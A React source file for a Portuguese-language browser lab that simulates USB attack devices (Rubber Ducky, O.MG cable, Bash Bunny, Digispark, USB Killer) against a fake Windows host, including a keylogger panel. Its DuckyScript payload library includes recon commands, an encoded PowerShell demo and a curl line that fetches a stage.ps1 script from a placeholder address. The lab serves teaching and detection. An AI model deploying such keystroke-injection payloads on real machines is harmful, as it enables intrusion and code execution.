import { useEffect, useMemo, useRef, useState } from 'react';
import {
  Bug,
  Cable,
  ChevronRight,
  Cpu,
  Eraser,
  HardDrive,
  Keyboard,
  Play,
  Power,
  RadioTower,
  RefreshCw,
  RotateCcw,
  ShieldAlert,
  Square,
  TerminalSquare,
  Usb,
  Wifi,
  Zap,
} from 'lucide-react';
import { USB_DEVICES, deviceKindLabel, usbId, type UsbDeviceId } from '../usb/devices';
import type { HostState } from '../usb/host';
import { useUsbLab, type UsbLabStatus } from '../usb/useUsbLab';

const STATUS_LABEL: Record<UsbLabStatus, { label: string; tone: string }> = {
  unplugged: { label: 'desconectado', tone: 'idle' },
  enumerating: { label: 'enumerando', tone: 'warn' },
  ready: { label: 'montado', tone: 'ok' },
  running: { label: 'executando', tone: 'ok' },
  done: { label: 'concluído', tone: 'ok' },
  fault: { label: 'falha de porta', tone: 'err' },
  error: { label: 'erro no payload', tone: 'err' },
};

interface LibraryEntry {
  id: string;
  title: string;
  description: string;
  devices?: UsbDeviceId[];
  script: string;
}

const PAYLOAD_LIBRARY: LibraryEntry[] = [
  {
    id: 'hello',
    title: 'Hello world',
    description: 'Abre o Bloco de Notas e digita uma linha. Payload mínimo para testar enumeração.',
    script: `REM Hello world
DELAY 800
GUI r
DELAY 700
STRINGLN notepad
ENTER
DELAY 900
STRINGLN Hello from a USB HID device.
`,
  },
  {
    id: 'recon',
    title: 'Recon do host',
    description: 'Abre o Prompt de Comando e consulta usuário, hostname e configuração de rede.',
    script: `REM Reconhecimento local
DELAY 700
GUI r
DELAY 700
STRINGLN cmd
ENTER
DELAY 900
STRINGLN whoami
ENTER
DELAY 450
STRINGLN hostname
ENTER
DELAY 450
STRINGLN ipconfig
ENTER
`,
  },
  {
    id: 'encoded',
    title: 'PowerShell codificado (demo)',
    description: 'Mostra um comando -EncodedCommand. O host simulado apenas registra e alerta.',
    script: `REM Demonstração de comando codificado
DELAY 800
GUI r
DELAY 800
STRINGLN powershell -NoProfile -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgACcAZABlAG0AbwAnAA==
ENTER
`,
  },
  {
    id: 'network',
    title: 'Requisição de rede (demo)',
    description: 'Tenta baixar um script com curl. O host bloqueia e registra a intenção.',
    script: `REM Download e execução — apenas demonstração
DELAY 800
GUI r
DELAY 800
STRINGLN cmd
ENTER
DELAY 900
STRINGLN curl -s http://192.0.2.10/stage.ps1 -o stage.ps1
ENTER
`,
  },
  {
    id: 'omg-remote',
    title: 'Gatilho remoto O.MG',
    description: 'Payload curto para acionar pelo botão “Gatilho Wi-Fi” com o cabo plugado.',
    devices: ['omg-cable'],
    script: `REM O.MG — gatilho remoto
DEFAULT_DELAY 25
DELAY 400
GUI r
DELAY 700
STRINGLN cmd
ENTER
DELAY 800
STRINGLN echo gatilho remoto recebido
ENTER
`,
  },
  {
    id: 'short',
    title: 'Payload curto (Digispark)',
    description: 'Cabe nos 6 KB do ATtiny85 e respeita o timing lento do V-USB.',
    devices: ['digispark'],
    script: `REM Digispark — mínimo
DELAY 1200
GUI r
DELAY 900
STRINGLN notepad
ENTER
DELAY 1000
STRINGLN ATtiny85 HID
`,
  },
];

function deviceIcon(id: UsbDeviceId, size = 18) {
  switch (id) {
    case 'rubber-ducky':
      return <Usb size={size} aria-hidden />;
    case 'omg-cable':
      return <Cable size={size} aria-hidden />;
    case 'bash-bunny':
      return <HardDrive size={size} aria-hidden />;
    case 'digispark':
      return <Cpu size={size} aria-hidden />;
    case 'usb-killer':
      return <Zap size={size} aria-hidden />;
  }
}

function StatusPill({ status }: { status: UsbLabStatus }) {
  const meta = STATUS_LABEL[status];
  return (
    <span className={`usb-status usb-status-${meta.tone}`}>
      <span className="dot" aria-hidden />
      {meta.label}
    </span>
  );
}

function TerminalWindow({ host, title }: { host: HostState; title: string }) {
  const bodyRef = useRef<HTMLDivElement>(null);
  useEffect(() => {
    const node = bodyRef.current;
    if (node) node.scrollTop = node.scrollHeight;
  }, [host.history.length, host.input]);

  return (
    <div className="usb-window usb-window-terminal">
      <div className="usb-window-title">
        <TerminalSquare size={12} aria-hidden /> {title}
      </div>
      <div className="usb-term-body" ref={bodyRef}>
        {host.history.map((line, index) => (
          <div key={index} className={`usb-term-line usb-term-${line.kind}`}>
            {line.kind === 'cmd' ? <span className="usb-prompt">C:\Users\local&gt;</span> : null} {line.text}
          </div>
        ))}
        <div className="usb-term-line usb-term-input">
          <span className="usb-prompt">C:\Users\local&gt;</span> {host.input}
          <span className="usb-caret" aria-hidden />
        </div>
      </div>
    </div>
  );
}

function EditorWindow({ host }: { host: HostState }) {
  return (
    <div className="usb-window usb-window-editor">
      <div className="usb-window-title">Bloco de Notas — sem título</div>
      <div className="usb-editor-body">
        {(host.editor.length ? host.editor : ['']).map((line, index) => (
          <div key={index} className="usb-editor-line">
            {line || '\u00a0'}
            {index === (host.editor.length ? host.editor.length : 1) - 1 ? <span className="usb-caret" aria-hidden /> : null}
          </div>
        ))}
      </div>
    </div>
  );
}

function RunDialog({ host }: { host: HostState }) {
  return (
    <div className="usb-window usb-window-run">
      <div className="usb-window-title">Executar</div>
      <div className="usb-run-body">
        <p className="small">Digite o nome de um programa, pasta, documento ou recurso da Internet.</p>
        <div className="usb-run-input">
          {host.runValue}
          <span className="usb-caret" aria-hidden />
        </div>
        <div className="usb-run-buttons">
          <span className="usb-mini-btn">OK</span>
          <span className="usb-mini-btn">Cancelar</span>
        </div>
      </div>
    </div>
  );
}

function HostScreen({
  host,
  connected,
  onOpenTerminal,
  onOpenRun,
  onToggleStart,
  onReset,
}: {
  host: HostState;
  connected: boolean;
  onOpenTerminal: () => void;
  onOpenRun: () => void;
  onToggleStart: () => void;
  onReset: () => void;
}) {
  const terminal = host.windows.find((window) => window.app === 'terminal');
  const editor = host.windows.find((window) => window.app === 'editor');
  const run = host.windows.find((window) => window.app === 'dialog');
  const hasWindow = Boolean(terminal || editor || run);

  return (
    <div className={`usb-host-screen ${host.portFault ? 'is-fault' : ''}`}>
      {host.portFault ? (
        <div className="usb-fault">
          <ShieldAlert size={30} aria-hidden />
          <strong>Porta USB em falha</strong>
          <p>{host.portFault}</p>
          <button className="btn btn-sm" onClick={onReset}>
            <RefreshCw size={13} /> Religar porta e host
          </button>
        </div>
      ) : host.locked ? (
        <div className="usb-fault usb-locked">
          <ShieldAlert size={30} aria-hidden />
          <strong>Sessão bloqueada</strong>
          <p>GUI+L foi enviado pelo payload. Reinicie o host para desbloquear.</p>
          <button className="btn btn-sm" onClick={onReset}>
            <RefreshCw size={13} /> Reiniciar host
          </button>
        </div>
      ) : (
        <>
          <div className="usb-desktop">
            {!hasWindow ? (
              <div className="usb-desktop-hint">
                <span className="usb-desktop-brand">VOLTIX-HOST</span>
                <p>
                  Área de trabalho simulada. Um payload com <code>GUI r</code> abre o diálogo Executar; um clique em{' '}
                  <strong>Terminal</strong> abre o prompt para digitação manual.
                </p>
              </div>
            ) : null}
            {run ? <RunDialog host={host} /> : null}
            {terminal ? <TerminalWindow host={host} title={terminal.title} /> : null}
            {editor ? <EditorWindow host={host} /> : null}
            {host.startMenu ? (
              <div className="usb-start-menu">
                <div className="usb-start-title">Iniciar</div>
                <button onClick={onOpenTerminal}>
                  <TerminalSquare size={14} /> Prompt de Comando
                </button>
                <button onClick={onOpenRun}>
                  <ChevronRight size={14} /> Executar…
                </button>
              </div>
            ) : null}
          </div>
          <div className="usb-taskbar">
            <button className="usb-start-btn" onClick={onToggleStart} aria-label="Menu Iniciar">
              ◧
            </button>
            <span className="usb-task-host">VOLTIX-HOST</span>
            <span className="usb-task-spacer" />
            {host.capsLock ? <span className="usb-task-flag">CAPS</span> : null}
            <span className={`usb-task-usb ${connected ? 'on' : ''}`}>
              <Usb size={11} aria-hidden /> {connected ? 'HID' : '—'}
            </span>
          </div>
        </>
      )}
    </div>
  );
}

export function UsbLabPage() {
  const lab = useUsbLab();
  const [logTab, setLogTab] = useState<'reports' | 'keylog' | 'events'>('reports');
  const [libraryOpen, setLibraryOpen] = useState(true);
  const plugged = lab.status !== 'unplugged' && lab.status !== 'error';
  const isKiller = lab.device.kind === 'power';
  const isBunnyStorage = lab.device.kind === 'hid-storage' && lab.mode === 'storage';
  const progressPct = lab.progress.total ? Math.round((lab.progress.done / lab.progress.total) * 100) : 0;

  const startAt = lab.reports[0]?.at ?? 0;
  const reportRows = useMemo(
    () =>
      lab.reports
        .slice(-160)
        .reverse()
        .map((entry) => ({
          ...entry,
          elapsed: startAt ? (entry.at - startAt) / 1000 : 0,
        })),
    [lab.reports, startAt],
  );

  const firstCompatible = useMemo(
    () => PAYLOAD_LIBRARY.filter((entry) => !entry.devices || entry.devices.includes(lab.deviceId)),
    [lab.deviceId],
  );

  return (
    <div className="page usb-page">
      <div className="page-head usb-page-head">
        <div>
          <div className="eyebrow">Bancada USB · HID de verdade, host simulado</div>
          <h1>Pendrives de ataque</h1>
          <p>
            DuckyScript compilado em relatórios USB HID de 8 bytes, com cinco dispositivos, editor, biblioteca de
            payloads e um host de desktop que reage às teclas. Nada sai do navegador.
          </p>
        </div>
        <div className="usb-head-actions">
          {lab.status === 'fault' ? (
            <button className="btn btn-primary" onClick={lab.resetHost}>
              <RefreshCw size={15} /> Religar porta
            </button>
          ) : (
            <button className={`btn ${plugged ? 'btn-ghost' : 'btn-primary'}`} onClick={plugged ? lab.unplug : lab.plug}>
              {plugged ? <Power size={15} /> : <Usb size={15} />}
              {plugged ? 'Desconectar' : 'Conectar ao host'}
            </button>
          )}
          {lab.status === 'done' ? (
            <button className="btn" onClick={lab.runAgain}>
              <RotateCcw size={14} /> Executar novamente
            </button>
          ) : null}
          {lab.device.kind === 'hid-wifi' && plugged ? (
            <button className="btn" onClick={lab.remoteTrigger}>
              <Wifi size={14} /> Gatilho Wi-Fi
            </button>
          ) : null}
        </div>
      </div>

      <div className="usb-grid">
        <div className="usb-side">
          <section className="card usb-card">
            <div className="usb-card-head">
              <div>
                <div className="eyebrow">Dispositivos</div>
                <h2>Escolha o hardware</h2>
              </div>
              <span className="badge">{USB_DEVICES.length}</span>
            </div>
            <div className="usb-device-list">
              {USB_DEVICES.map((device) => {
                const active = device.id === lab.deviceId;
                return (
                  <button
                    key={device.id}
                    className={`usb-device ${active ? 'active' : ''}`}
                    onClick={() => lab.selectDevice(device.id)}
                    disabled={plugged && !active}
                    aria-pressed={active}
                  >
                    <span className="usb-device-icon">{deviceIcon(device.id)}</span>
                    <span className="usb-device-copy">
                      <strong>{device.name}</strong>
                      <span>{device.short}</span>
                    </span>
                    <span className="usb-device-meta">
                      <span className="mono">{usbId(device)}</span>
                      <em>{deviceKindLabel(device.kind)}</em>
                    </span>
                  </button>
                );
              })}
            </div>
          </section>

          <section className="card usb-card usb-spec-card">
            <div className="usb-card-head">
              <div>
                <div className="eyebrow">Perfil do dispositivo</div>
                <h2>{lab.device.name}</h2>
              </div>
              <StatusPill status={lab.status} />
            </div>
            <dl className="usb-specs">
              <div>
                <dt>VID:PID</dt>
                <dd className="mono">{usbId(lab.device)}</dd>
              </div>
              <div>
                <dt>Fabricante</dt>
                <dd>{lab.device.manufacturer}</dd>
              </div>
              <div>
                <dt>Produto</dt>
                <dd>{lab.device.product}</dd>
              </div>
              <div>
                <dt>Buffer</dt>
                <dd className="mono">{lab.device.maxScriptBytes.toLocaleString('pt-BR')} B</dd>
              </div>
              <div>
                <dt>Timing base</dt>
                <dd className="mono">{lab.device.keyDelayMs} ms/tecla</dd>
              </div>
            </dl>
            <div className="usb-capabilities">
              {lab.device.capabilities.map((item) => (
                <div key={item} className="usb-capability">
                  <ChevronRight size={12} aria-hidden /> {item}
                </div>
              ))}
            </div>
            <div className="usb-limits">
              <strong>Limitações do modelo</strong>
              <ul>
                {lab.device.limitations.map((item) => (
                  <li key={item}>{item}</li>
                ))}
              </ul>
            </div>
          </section>
        </div>

        <div className="usb-main">
          <section className="card usb-host-card">
            <div className="usb-host-head">
              <div>
                <div className="eyebrow">Host de destino</div>
                <h2>VOLTIX-HOST · desktop simulado</h2>
              </div>
              <div className="usb-host-tools">
                <button className="btn btn-sm" onClick={lab.openHostTerminal}>
                  <TerminalSquare size={13} /> Terminal
                </button>
                <button className="btn btn-sm" onClick={lab.openHostRunDialog}>
                  <ChevronRight size={13} /> Executar
                </button>
                <button className="btn btn-sm" onClick={lab.resetHost} title="Reinicia o host e desconecta o dispositivo">
                  <RefreshCw size={13} /> Reiniciar
                </button>
              </div>
            </div>
            <HostScreen
              host={lab.host}
              connected={plugged}
              onOpenTerminal={lab.openHostTerminal}
              onOpenRun={lab.openHostRunDialog}
              onToggleStart={lab.toggleStartMenu}
              onReset={lab.resetHost}
            />
            <div className="usb-host-keyboard">
              <Keyboard size={14} aria-hidden />
              <input
                aria-label="Teclado físico do host simulado"
                placeholder="Clique aqui e digite no host — Enter executa, Backspace apaga"
                onKeyDown={(event) => {
                  if (event.ctrlKey || event.metaKey || event.altKey) return;
                  if (event.key === 'Enter') {
                    event.preventDefault();
                    lab.typeOnHost('\n');
                  } else if (event.key === 'Backspace') {
                    event.preventDefault();
                    lab.typeOnHost('\b');
                  } else if (event.key.length === 1) {
                    event.preventDefault();
                    lab.typeOnHost(event.key);
                  }
                }}
              />
              <span className="small muted">teclado do host</span>
            </div>
          </section>

          <section className="card usb-payload-card">
            <div className="usb-payload-head">
              <div>
                <div className="eyebrow">Payload</div>
                <h2>{isKiller ? 'Modelo de potência' : isBunnyStorage ? 'Volume BUNNY' : 'DuckyScript 1.0'}</h2>
              </div>
              {lab.device.kind === 'hid-storage' ? (
                <div className="usb-mode-switch" role="group" aria-label="Modo do Bash Bunny">
                  <button
                    className={lab.mode === 'hid' ? 'active' : ''}
                    onClick={() => lab.setMode('hid')}
                    disabled={plugged}
                  >
                    HID
                  </button>
                  <button
                    className={lab.mode === 'storage' ? 'active' : ''}
                    onClick={() => lab.setMode('storage')}
                    disabled={plugged}
                  >
                    Armazenamento
                  </button>
                </div>
              ) : null}
            </div>

            {isKiller ? (
              <div className="usb-killer-box">
                <Zap size={30} aria-hidden />
                <div>
                  <strong>Sem payload: o USB Killer é um modelo elétrico.</strong>
                  <p>
                    Ao conectar, os capacitores carregam por ~3 s e a descarga é aplicada às linhas de dados do host
                    simulado. A porta entra em falha e só volta com “Religar porta e host”. Nenhuma tensão real é gerada.
                  </p>
                  <p className="usb-danger">Nunca conecte um USB desconhecido. Este modelo existe para estudar detecção e proteção.</p>
                </div>
              </div>
            ) : isBunnyStorage ? (
              <div className="usb-volume">
                <div className="usb-volume-head">
                  <HardDrive size={15} aria-hidden /> BUNNY ({lab.storageFiles.length} itens)
                </div>
                {lab.storageFiles.map((file) => (
                  <div key={file.name} className="usb-volume-row">
                    <span className={`usb-file-kind ${file.kind}`}>{file.kind === 'folder' ? '▸' : file.kind === 'script' ? '⌘' : '▤'}</span>
                    <span className="mono">{file.name}</span>
                    <span className="usb-volume-size">{file.size}</span>
                  </div>
                ))}
                <p className="small muted">
                  O switch está na posição de armazenamento; o host monta o volume, mas não executa o payload.txt. Mude para
                  HID, desconecte e conecte de novo para executar o script.
                </p>
              </div>
            ) : (
              <>
                <div className="usb-editor-wrap">
                  <div className="usb-line-numbers" aria-hidden>
                    {lab.script.split('\n').map((_, index) => (
                      <span key={index}>{index + 1}</span>
                    ))}
                  </div>
                  <textarea
                    className="usb-editor"
                    value={lab.script}
                    onChange={(event) => lab.setScript(event.target.value)}
                    spellCheck={false}
                    aria-label={`Payload DuckyScript do ${lab.device.name}`}
                    disabled={lab.status === 'running'}
                  />
                </div>
                <div className="usb-payload-meta">
                  <span>
                    <strong>{lab.compiled.bytes.toLocaleString('pt-BR')}</strong> /{' '}
                    {lab.device.maxScriptBytes.toLocaleString('pt-BR')} B
                  </span>
                  <span>
                    <strong>{lab.compiled.keystrokes}</strong> teclas
                  </span>
                  <span>
                    <strong>{(lab.compiled.estimatedMs / 1000).toFixed(2)}</strong> s estimados
                  </span>
                  <span>
                    <strong>{lab.compiled.steps.length}</strong> passos HID
                  </span>
                  <label className="usb-speed">
                    Velocidade
                    <select value={lab.speed} onChange={(event) => lab.setSpeed(Number(event.target.value))}>
                      <option value={1}>1×</option>
                      <option value={2}>2×</option>
                      <option value={4}>4×</option>
                    </select>
                  </label>
                </div>
                {lab.compiled.issues.length ? (
                  <div className="usb-issues">
                    {lab.compiled.issues.slice(0, 6).map((issue, index) => (
                      <div key={index} className={`usb-issue ${issue.severity}`}>
                        <span className="mono">L{issue.line}</span> {issue.message}
                      </div>
                    ))}
                  </div>
                ) : null}
                {lab.error ? <div className="notice warn usb-error">{lab.error}</div> : null}
                <div className="usb-run-row">
                  {lab.status === 'running' ? (
                    <button className="btn" onClick={lab.unplug}>
                      <Square size={13} /> Parar e desconectar
                    </button>
                  ) : (
                    <button
                      className="btn btn-primary"
                      onClick={plugged ? lab.runAgain : lab.plug}
                      disabled={!lab.compiled.ok || lab.compiled.bytes > lab.device.maxScriptBytes}
                    >
                      <Play size={14} /> {plugged ? 'Executar novamente' : 'Conectar e executar'}
                    </button>
                  )}
                  <div className="usb-progress" aria-label={`Progresso ${progressPct}%`}>
                    <div className="usb-progress-track">
                      <div className="usb-progress-fill" style={{ width: `${progressPct}%` }} />
                    </div>
                    <span className="mono">
                      {lab.progress.done}/{lab.progress.total || lab.compiled.steps.length}
                    </span>
                  </div>
                </div>
              </>
            )}

            {!isKiller ? (
              <div className="usb-library">
                <button className="usb-library-toggle" onClick={() => setLibraryOpen((value) => !value)}>
                  <ChevronRight size={13} className={libraryOpen ? 'open' : ''} aria-hidden />
                  Biblioteca de payloads ({firstCompatible.length})
                </button>
                {libraryOpen ? (
                  <div className="usb-library-list">
                    {firstCompatible.map((entry) => (
                      <div key={entry.id} className="usb-library-item">
                        <div>
                          <strong>{entry.title}</strong>
                          <p>{entry.description}</p>
                        </div>
                        <button className="btn btn-sm" onClick={() => lab.setScript(entry.script)} disabled={lab.status === 'running'}>
                          Usar
                        </button>
                      </div>
                    ))}
                  </div>
                ) : null}
              </div>
            ) : null}
          </section>

          {lab.device.kind === 'hid-wifi' ? (
            <section className="card usb-keylog-card">
              <div className="usb-payload-head">
                <div>
                  <div className="eyebrow">O.MG Cable</div>
                  <h2>Keylogger e exfiltração</h2>
                </div>
                <button
                  className={`btn btn-sm ${lab.keylogger ? 'btn-primary' : ''}`}
                  onClick={() => lab.setKeylogger(!lab.keylogger)}
                  disabled={!plugged}
                >
                  <Bug size={13} /> {lab.keylogger ? 'Keylogger ativo' : 'Ativar keylogger'}
                </button>
              </div>
              <p className="small muted">
                Captura o que for digitado no host simulado enquanto o cabo está plugado — inclusive os payloads, que
                passam pelo mesmo caminho HID. {lab.keylog.length} caractere(s) no buffer.
              </p>
              <div className="usb-keylog-buffer">
                {lab.keylog.length ? lab.keylog.join('') : '— buffer vazio —'}
              </div>
              <div className="usb-keylog-actions">
                <button className="btn btn-sm" onClick={lab.clearKeylog} disabled={!lab.keylog.length}>
                  <Eraser size={13} /> Limpar buffer
                </button>
                <span className="small muted">o buffer fica só na memória da página</span>
              </div>
            </section>
          ) : null}
        </div>
      </div>

      <section className="card usb-logs-card">
        <div className="usb-logs-head">
          <div className="tabs usb-log-tabs" role="tablist" aria-label="Logs do laboratório USB">
            <button className={logTab === 'reports' ? 'active' : ''} onClick={() => setLogTab('reports')}>
              Relatórios HID <span className="badge">{lab.reports.length}</span>
            </button>
            <button className={logTab === 'keylog' ? 'active' : ''} onClick={() => setLogTab('keylog')}>
              Keylogger <span className="badge">{lab.keylog.length}</span>
            </button>
            <button className={logTab === 'events' ? 'active' : ''} onClick={() => setLogTab('events')}>
              Eventos do host <span className="badge">{lab.host.history.length}</span>
            </button>
          </div>
          <div className="usb-logs-actions">
            <button className="btn btn-sm" onClick={lab.clearReports} disabled={!lab.reports.length}>
              <Eraser size={13} /> Limpar relatórios
            </button>
          </div>
        </div>

        {logTab === 'reports' ? (
          lab.reports.length ? (
            <div className="usb-report-table">
              <div className="usb-report-row usb-report-head">
                <span>t</span>
                <span>linha</span>
                <span>ação</span>
                <span>relatório (mod · keycodes)</span>
              </div>
              <div className="usb-report-body">
                {reportRows.map((entry) => (
                  <div key={entry.id} className="usb-report-row">
                    <span className="mono">{entry.elapsed.toFixed(2)}s</span>
                    <span className="mono">L{entry.line}</span>
                    <span>{entry.label}</span>
                    <span className="mono usb-report-bytes">{entry.report}</span>
                  </div>
                ))}
              </div>
            </div>
          ) : (
            <div className="panel-empty">
              <RadioTower size={20} aria-hidden />
              <p>
                Nenhum relatório ainda. Conecte um dispositivo HID e execute um payload, ou abra o terminal do host e
                digite manualmente.
              </p>
            </div>
          )
        ) : null}

        {logTab === 'keylog' ? (
          <div className="usb-events">
            {lab.keylog.length ? (
              <pre className="usb-keylog-pre">{lab.keylog.join('')}</pre>
            ) : (
              <div className="panel-empty">
                <Bug size={20} aria-hidden />
                <p>Ative o keylogger do O.MG e digite no host ou execute um payload para ver o buffer.</p>
              </div>
            )}
          </div>
        ) : null}

        {logTab === 'events' ? (
          <div className="usb-events">
            {lab.host.history.map((line, index) => (
              <div key={index} className={`usb-event usb-event-${line.kind}`}>
                <span className="usb-event-kind">{line.kind}</span>
                <span>{line.text}</span>
              </div>
            ))}
          </div>
        ) : null}
      </section>

      <div className="notice info usb-footnote">
        <ShieldAlert size={15} aria-hidden />
        <div>
          <strong>Escopo real:</strong> o parser, os relatórios HID e o host são implementados de verdade no navegador. O
          “Windows” da tela é uma simulação: nenhum comando, requisição de rede ou tecla atinge o seu sistema. Os VID/PID
          são ilustrativos — dispositivos reais podem se apresentar de outra forma.
        </div>
      </div>
    </div>
  );
}
